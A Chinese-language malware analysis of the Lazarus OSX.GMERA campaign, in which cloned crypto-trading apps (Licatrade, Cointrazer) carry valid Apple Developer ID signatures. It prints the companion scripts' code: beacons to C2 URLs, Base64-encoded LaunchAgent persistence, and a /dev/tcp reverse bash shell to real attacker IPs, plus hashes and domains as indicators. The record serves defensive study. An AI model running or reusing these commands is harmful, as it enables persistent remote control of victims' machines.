# [sample] 朝鲜 Lazarus OSX.GMERA 克隆加密货币交易端 Licatrade（合法苹果开发者签名与配套 Base64 反连脚本实样）

* **攻击类型**：APT 定向恶意软件投递（滥用有效 Apple Developer ID 签名的克隆加密货币交易应用 + 配套 Base64 混淆 LaunchAgent 与反弹 Shell 后门）
* **活跃时间与地区**：Objective-See 公开归档实样（具体首次捕获日期未在本地档案标明） · 归属朝鲜 Lazarus 组织 `OSX.GMERA` 跨代 macOS 行动序列（主要针对加密货币行业与交易从业者定向渗透；原文未披露具体发案数量与受害人数）
* **涉事软件与样本**：核心克隆交易端 `Licatrade`（归档内路径 `GMERA/Licatrade/Licatrade`，56,512 字节 64 位 Mach-O，SHA-256：`49feb795e6d9bce63ee445e581c4cf4a8297fbf7848b6026538298d708bed172`，CodeSign ID：`com.trading.Licatrade.app`，有效开发者签名：`Developer ID Application: Andrey Novoselov (M8WVDT659T)`）；同归档配套交易端 `Cointrazer`（SHA-256：`138a54a0a1fe717cf0ffd63ef2a27d296456b5338aed8ef301ad0e90b0fe25ae`，有效开发者签名：`Developer ID Application: Andrei Sobolev (A265HSB92F)`）；配套载荷与诱饵成员 `run.sh`（1,193 字节）、`nytyntrun.sh`（2,431 字节）、`readme.txt`、`Trial_Stockfoli_1.zip`、`Trial_Stockfoli_2.zip`；原始归档 `GMERA.zip`（标注 SHA-256：`c08c30e956c20ba2c2b4f671344dcf5c45ff66c9b03d32fad58951bc543d86bd`）；持久化文件 `/tmp/.com.apple.system.plist`、`$HOME/Library/LaunchAgents/.com.apple.system.plist`、`/tmp/.com.apple.upd.plist`、`$HOME/Library/LaunchAgents/.com.apple.upd.plist`（Label：`com.apples.apps.upd`，临时脚本 `/tmp/.fil.sh`，日志 `/tmp/loglog`）；C2 URL 与反弹 Shell 端点 `http://stepbystepby.com/link.php?`、`193.37.212.97:25733`（`Licatrade` / `run.sh` 侧）与 `http://nagsrsdfsudinasa.com/link.php?`、`85.217.171.87:25733`（`Cointrazer` / `nytyntrun.sh` 侧）；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/OSX.GMERA_49feb795e6d9_GMERA.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/OSX.GMERA_49feb795e6d9bce6.bin`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：克隆加密货币交易端与试用包社工投递

* **行为序列与强迫交互**：
  1. 朝鲜 Lazarus 组织在 `OSX.GMERA` 行动中，将恶意程序伪装为名为 `Licatrade`（以及同包 `Cointrazer`）的加密货币交易终端应用，并附带 `Trial_Stockfoli_1.zip`、`Trial_Stockfoli_2.zip` 试用包诱饵定向投递给加密货币从业者或交易用户。
  2. 两个克隆应用均携带真实的 Apple Developer ID 合法签名证书（`Licatrade` 签名主体为 `Andrey Novoselov (M8WVDT659T)`，`Cointrazer` 签名主体为 `Andrei Sobolev (A265HSB92F)`），用于在目标主机双击启动时降低 macOS Gatekeeper 拦截告警与用户安全戒心。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：伪装交易应用启动并派生隐藏 Shell 脚本

* **行为序列与强迫交互**：
  1. 受害者运行 `Licatrade` 后，该 AppKit/Swift 桌面应用导入 `_OBJC_CLASS_$_NSTask` 执行外部 Shell 命令链，同时二进制内部包含大小写变异的解释器路径字符串 `/bin/basH` 以规避常规 `/bin/bash` 静态匹配。
  2. 在 `OSX.GMERA` 家族外部情报记载中，此类克隆交易端可呈现正常交易界面或以安全更新/验证为幌子弹出原生系统密码框及后台隐身驻留；本本地解包实样 `Licatrade` 静态文本字段为空，交互式密码弹窗原文未在静态字节中直接提取，具体指令落地由配套 `run.sh` 与 `nytyntrun.sh` 完成。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：主机指纹回传与伪装系统命名的 LaunchAgent 持久化

* **行为序列与强迫交互**：
  1. 配套脚本 `run.sh` 采集当前用户名（`whoami`）与外网出口 IP（`curl -s ipecho.net/plain`），经字符清洗转小写后向专属 C2 接口 `http://stepbystepby.com/link.php?${whoami}&${ip}` 发送签到请求；同套件另一分支 `nytyntrun.sh` 则向 `/tmp/.fil.sh` 解码写出脚本并回连 `http://nagsrsdfsudinasa.com/link.php?${whoami}&${ip}`，同时将调试日志追加至 `/tmp/loglog`。
  2. `run.sh` 将 Base64 编码的持久化载荷解码写入隐藏文件 `/tmp/.com.apple.system.plist`，复制至 `$HOME/Library/LaunchAgents/.com.apple.system.plist` 并执行 `launchctl load`；`nytyntrun.sh` 则解码写出标准的 XML LaunchAgent 配置 `/tmp/.com.apple.upd.plist` 与 `$HOME/Library/LaunchAgents/.com.apple.upd.plist`，使用仿冒苹果前缀的 typosquatting 服务名 `com.apples.apps.upd`（`RunAtLoad = true`、`KeepAlive = true`）并执行 `launchctl load`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：周期性清除旧会话并建立 `screen` 反弹 Bash 控制通道

* **行为序列与强迫交互**：
  1. `run.sh` 与 `nytyntrun.sh` 均使用 `screen -d -m bash -c 'bash -i >/dev/tcp/<C2_IP>/25733 0>&1'` 在后台脱离终端会话，分别向 `193.37.212.97:25733` 与 `85.217.171.87:25733` 建立交互式反弹 Bash Shell。
  2. 持久化配置的循环脚本每隔 `10000` 秒清理既有 `screen` 会话及占用 `25733` 端口的进程（`lsof -ti :25733 | xargs kill -9`），重新拉起反弹 Shell 通道，确保攻击者长期维持对失陷 macOS 设备的远程交互控制与后续信息窃取能力。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Mach-O 签名链与结构取证（`49feb795_Licatrade`，56,512 字节）**：
  * 文件头 magic 为 `cffaedfe`（`x86_64` 64 位 Mach-O，25 条加载命令，92 个符号），链接 `AppKit`、`CoreFoundation`、`Foundation` 与 Swift 运行时，导入 `_OBJC_CLASS_$_NSTask`，包含 `application:didFailToRegisterForRemoteNotificationsWithError:`、`applicationDidChangeScreenParameters:` 等 AppKit 生命周期方法。
  * 代码签名链：`Apple Certification Authority` → `Developer ID Certification Authority` → `Developer ID Application: Andrey Novoselov (M8WVDT659T)`，签名标识 `signing_id=com.trading.Licatrade.app`（非 ad-hoc）。二进制内含明文 C2 `http://stepbystepby.com/link.php?` 及大小写变异路径 `/bin/basH`。
  * 同归档另一克隆终端 `138a54a0_Cointrazer`（56,224 字节，SHA-256 `138a54a0a1fe717cf0ffd63ef2a27d296456b5338aed8ef301ad0e90b0fe25ae`）携带独立开发者证书 `Developer ID Application: Andrei Sobolev (A265HSB92F)`，外联独立域名 `http://nagsrsdfsudinasa.com/link.php?`。（注：早先归档摘要曾提及 `com.appIe.Trezarusios.Trezarus` 大写 `I` 同形字标识，在本地 `49feb795_Licatrade` 的 CodeDirectory 中未出现，其实际签名标识为 `com.trading.Licatrade.app`。）

* **配套脚本静默投递与多重 Base64 持久化实样（`ad27ae07_run.sh` 与 `eacf7e38_nytyntrun.sh`）**：

```bash
# ad27ae07_run.sh 核心片段
whoami="$(remove_spec_char `whoami`)"
ip="$(remove_spec_char `curl -s ipecho.net/plain`)"
req=`curl -ks "http://stepbystepby.com/link.php?${whoami}&${ip}"`

plist_text="ZWNobyAnc2R2a21z..."
echo "$plist_text" | base64 --decode > "/tmp/.com.apple.system.plist"
cp "/tmp/.com.apple.system.plist" "$HOME/Library/LaunchAgents/.com.apple.system.plist"
launchctl load "/tmp/.com.apple.system.plist"
scre=`screen -d -m bash -c 'bash -i >/dev/tcp/193.37.212.97/25733 0>&1'`
```

```xml
<!-- eacf7e38_nytyntrun.sh 两层 Base64 解码后写入的 .com.apple.upd.plist -->
<plist version="1.0">
<dict>
	<key>KeepAlive</key>
	<true/>
	<key>Label</key>
	<string>com.apples.apps.upd</string>
	<key>ProgramArguments</key>
	<array>
		<string>sh</string>
		<string>-c</string>
		<string>echo 'd2hpbGUgOjsgZG8gc2xlZXAgMTAwMDA7IHNjcmVlbiAtWCBxdWl0OyBsc29mIC10aSA6MjU3MzMgfCB4YXJncyBraWxsIC05OyBzY3JlZW4gLWQgLW0gYmFzaCAtYyAnYmFzaCAtaSA+L2Rldi90Y3AvODUuMjE3LjE3MS44Ny8yNTczMyAwPiYxJzsgZG9uZQ==' | base64 --decode | bash</string>
	</array>
	<key>RunAtLoad</key>
	<true/>
</dict>
</plist>
```

* **静态对抗特征总结**：
  * **一包多证书分域隔离**：同一套件内的两个伪装交易端分别使用不同的合法 Developer ID 证书（`M8WVDT659T` 与 `A265HSB92F`）并配对完全独立的 C2 域名与反弹 IP，降低单点封禁或证书吊销对整轮行动的影响。
  * **嵌套 Base64 + 隐藏点文件 + 仿苹果 Label**：`nytyntrun.sh` 采用外层 Base64 释放 `/tmp/.fil.sh`、中层 Base64 生成 `.com.apple.upd.plist`、内层 Base64 嵌入 `ProgramArguments` 循环命令的三层编码结构，并以点文件命名（`.com.apple.system.plist` / `.com.apple.upd.plist`）与 typosquatting 标签 `com.apples.apps.upd` 伪装系统常驻服务。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本档案基于 Objective-See 本地归档实样与静态逆向整理，关联父级事件档案：`[APT] 朝鲜Lazarus与Slow Pisces跨代macOS行动（Dacls、WatchCat、GMERA、BotKing与RNStealer）.md`）
* **真实下载样本**：
  * 来源池：Objective-See 公开恶意样本归档库（本地归档 `GMERA.zip`，标注 SHA-256：`c08c30e956c20ba2c2b4f671344dcf5c45ff66c9b03d32fad58951bc543d86bd`）
  * 核心样本 SHA-256：`49feb795e6d9bce63ee445e581c4cf4a8297fbf7848b6026538298d708bed172`（`Licatrade`）
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/OSX.GMERA_49feb795e6d9_GMERA.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/OSX.GMERA_49feb795e6d9bce6.bin`
  * 语料库离线归档路径：[49feb795_Licatrade](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/49feb795e6d9bce6/inner_extracted/49feb795_Licatrade)、[ad27ae07_run.sh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/49feb795e6d9bce6/inner_extracted/ad27ae07_run.sh)、[eacf7e38_nytyntrun.sh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/49feb795e6d9bce6/inner_extracted/eacf7e38_nytyntrun.sh)
